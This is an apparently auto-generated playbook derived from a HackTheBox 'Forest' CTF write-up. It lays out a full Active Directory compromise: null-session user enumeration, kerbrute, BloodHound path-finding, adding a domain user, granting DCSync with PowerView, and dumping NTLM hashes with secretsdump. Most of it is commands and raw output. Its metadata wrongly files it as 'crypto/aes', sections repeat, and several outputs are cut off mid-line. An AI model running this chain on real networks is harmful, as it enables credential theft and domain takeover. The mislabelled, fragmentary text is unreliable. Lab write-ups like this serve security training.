# Reconnaissance

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8EA780D3FF2DA76E`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Forest/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Forest/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** CTFs
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} Based on LDAP, Kerberos, DNS, this is a Windows Active Directory machine. Netbios gives us the FQDN as FOREST.htb.local, so we can add that to our /etc/hosts

## Concept

nmap -sC -sV {target_ip} Based on LDAP, Kerberos, DNS, this is a Windows Active Directory machine. Netbios gives us the FQDN as FOREST.htb.local, so we can add that to our /etc/hosts

## Objective

Reproduce the documented solution for Reconnaissance and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- crackmapexec smb
- crackmapexec smb (command 2)
- kerbrute

## Tools

nmap, file, hashcat, crackmapexec, impacket, bloodhound, evil-winrm

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} Based on LDAP, Kerberos, DNS, this is a Windows Active Directory machine. Netbios gives us the FQDN as FOREST.htb.local, so we can add that to our /etc/hosts

**Expected:** PORT     STATE SERVICE      VERSION
53/tcp   open  domain?
88/tcp   open  kerberos-sec Microsoft Windows Kerberos (server time: 2023-06-04 19:55:08Z)
135/tcp  open  msrpc        Microsoft Windows RPC
139/tcp  open  netbios-ssn  Microsoft Windows netbios-ssn
389/tcp  open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds (workgroup: HTB)
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
Service Info: Host: FOREST; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 2h26m50s, deviation: 4h02m32s, median: 6m48s
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|

### analysis: crackmapexec smb

cme smb {target_ip} -u '' -p '' --groups --local-groups --loggedon-users --sessions --users --shares --pass-pol We get some useful information including a list of users:

Documented artifact:
SMB         {target_ip}    445    FOREST           [*] Windows Server 2016 Standard 14393 x64 (name:FOREST) (domain:htb.local) (signing:True) (SMBv1:True)
SMB         {target_ip}    445    FOREST           [-] htb.local\: STATUS_ACCESS_DENIED 
SMB         {target_ip}    445    FOREST           [-] Error enumerating shares: SMB SessionError: STATUS_ACCESS_DENIED({Access Denied} A process has requested access to an object but has not been granted those access rights.)
SMB         {target_ip}    445    FOREST           [-] Error enumerating logged on users: SMB SessionError: STATUS_ACCESS_DENIED({Access Denied} A process has requested access to an object but has not been granted those access rights.)
SMB         {target_ip}    445    FOREST           [-] Error enumerating domain users using dc ip {target_ip}: NTLM needs domain\username and a password
SMB         {target_ip}    445    FOREST           [*] Trying with SAMRPC protocol
SMB         {target_ip}    445    FOREST           [+] Enumerated domain user(s)
SMB         {target_ip}    445    FOREST           htb.local\Administrator                  Built-in account for administering the computer/domain
SMB         10.10.10

### analysis: crackmapexec smb (command 2)

cme smb {target_ip} -u '' -p '' --groups --local-groups --loggedon-users --sessions --users --shares --pass-pol We get some useful information including a list of users:

Documented artifact:
htb.local\Administrator
htb.local\Guest
htb.local\krbtgt
htb.local\DefaultAccount
htb.local\$331000-VK4ADACQNUCA
htb.local\SM_2c8eef0a09b545acb
htb.local\SM_ca8c2ed5bdab4dc9b
htb.local\SM_75a538d3025e4db9a
htb.local\SM_681f53d4942840e18
htb.local\SM_1b41c9286325456bb
htb.local\SM_9b69f1b9d2cc45549
htb.local\SM_7c96b981967141ebb
htb.local\SM_c75ee099d0a64c91b
htb.local\SM_1ffab36a2f5f479cb
htb.local\HealthMailboxc3d7722
htb.local\HealthMailboxfc9daad
htb.local\HealthMailboxc0a90c9
htb.local\HealthMailbox670628e
htb.local\HealthMailbox968e74d
htb.local\HealthMailbox6ded678
htb.local\HealthMailbox83d6781
htb.local\HealthMailboxfd87238
htb.local\HealthMailboxb01ac64
htb.local\HealthMailbox7108a4e
htb.local\HealthMailbox0659cc1
htb.local\sebastien
htb.local\lucinda
htb.local\svc-alfresco
htb.local\andy
htb.local\mark
htb.local\santi

### analysis: kerbrute

Since we have a list of users, we can try using kerbrute: I put the users in a file called users.list kerbrute -d htb.local --dc=forest.htb.local userenum users.list All the usernames are valid and we get a hash for the svc-alfresco user

Documented artifact:
__             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,  Using KDC(s):
2023/06/04 15:32:31 >  	forest.htb.local:88

2023/06/04 15:32:31 >  [+] VALID USERNAME:	 Administrator@htb.local
2023/06/04 15:32:31 >  [+] VALID USERNAME:	 HealthMailbox968e74d@htb.local
2023/06/04 15:32:31 >  [+] VALID USERNAME:	 HealthMailboxfc9daad@htb.local
2023/06/04 15:32:31 >  [+] VALID USERNAME:	 HealthMailboxc0a90c9@htb.local
2023/06/04 15:32:31 >  [+] VALID USERNAME:	 HealthMailbox6ded678@htb.local
2023/06/04 15:32:31 >  [+] VALID USERNAME:	 HealthMailboxc3d7722@htb.local
2023/06/04 15:32:31 >  [+] VALID USERNAME:	 HealthMailbox670628e@htb.local
2023/06/04 15:32:31 >  [+] VALID USERNAME:	 HealthMailbox83d6781@htb.local
2023/06/04 15:32:31 >  [+] VALID USERNAME:	 HealthMailboxb01ac64@htb.local
2023/06/04 15:32:31 >  [+] VALID USERNAME:	 HealthMailboxfd87238@htb.local
2023/06/04 15:32:31 >  [+] VALID USERNAME:	 sebastien@htb.

### analysis: BloodHound

We can upload and run SharpHound.exe -c all to grab data for BloodHound Once uploaded, we can mark the svc-alfresco user as owned and look at the shortest path to DA from owned principals The service user is a member of the Account Operators group, which has GenericAll permissions over the Exchange Windows Permissions group We can add a new user with net user adam password /add /domain According to the abuse information on BloodHound, we can add this user to the appropriate group with: net group

```bash
$pass = ConvertTo-SecureString 'password' -AsPlaintext -Force

$cred = New-Object System.Management.Automation.PSCredential('htb\adam', $pass)

Import-Module .\PowerView.ps1
Add-DomainObjectAcl -Credential $cred -TargetIdentity forest.htb.local -Rights DCSync
```

### exfiltration: secretsdump

Now that the adam user has DCSync permissions, we can run the following command from impacket to dump secrets: secretsdump.py -dc-ip {target_ip} 'htb.local/adam:password@{target_ip}' We now have the hashes for the users on the account

```bash
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
htb.local\Administrator:500:aad3b435b51404eeaad3b435b51404ee:32693b11e6aa90eb43d32c72a07ceea6:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:819af826bb148e603acb0f33d17632f8:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\$331000-VK4ADACQNUCA:1123:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\SM_2c8eef0a09b545acb:1124:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\SM_ca8c2ed5bdab4dc9b:1125:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\SM_75a538d3025e4db9a:1126:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\SM_681f53d4942840e18:1127:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\SM_1b41c9286325456bb:1128:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\SM_9b69f1b9d2cc45549:1129:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\SM_7c96b981967141ebb:1130:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\SM_c75ee099d0a64c91b:1131:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\SM_1ffab36a2f5f479cb:1132:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
htb.local\HealthMailboxc3d7722:1134:aad3b435b51404eeaad3b435b51404ee:4761b9904a3d88c9c9341ed081b4ec6f:::
htb.local\HealthMailboxfc9daad:1135:aad3b435b51404eeaad3b435b51404ee:5e89fd2c745d7de396a0152f0e130f44:::
htb.local\HealthMailboxc0a90c9:1136:aad3b435b51404eeaad3b435b51404ee:3b4ca7bcda9485fa39616888b9d43f05:::
htb.local\HealthMailbox670628e:1137:aad3b435b51404eeaad3b435b51404ee:e364467872c4b4d1aad555a9e62bc88a:::
htb.local\HealthMailbox968e74d:1138:aad3b435b51404eeaad3b435b51404ee:ca4f125b226a0adb0a4b1b39b7cd63a9:::
htb.local\HealthMailbox6ded678:1139:aad3b435b51404eeaad3b435b51404ee:c5b934f77c3424195ed0adfaae47f555:::
htb.local\HealthMailbox83d6781:1140:aad3b435b51404eeaad3b435b51404ee:9e8b2242038d28f141cc47ef932ccdf5:::
htb.local\HealthMailboxfd87238:1141:aad3b435b51404eeaad3b435b51404ee:f2fa616eae0d0546fc43b768f7c9eeff:::
htb.local\HealthMailboxb01ac64:1142:aad3b435b51404eeaad3b435b51404ee:0d17cfde47abc8cc3c58dc2154657203:::
htb.local\HealthMailbox7108a4e:1143:aad3b435b51404eeaad3b435b51404ee:d7baeec71c5108ff181eb9ba9b60c355:::
htb.local\HealthMailbox0659cc1:1144:aad3b435b51404eeaad3b435b51404ee:900a4884e1ed00dd6e36872859c03536:::
htb.local\sebastien:1145:aad3b435b51404eeaad3b435b51404ee:96246d980e3a8ceacbf9069173fa06fc:::
htb.local\lucinda:1146:aad3b435b51404eeaad3b435b51404ee:4c2af4b2cd8a15b1ebd0ef6c58b879c3:::
htb.local
```

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Forest/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Forest/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
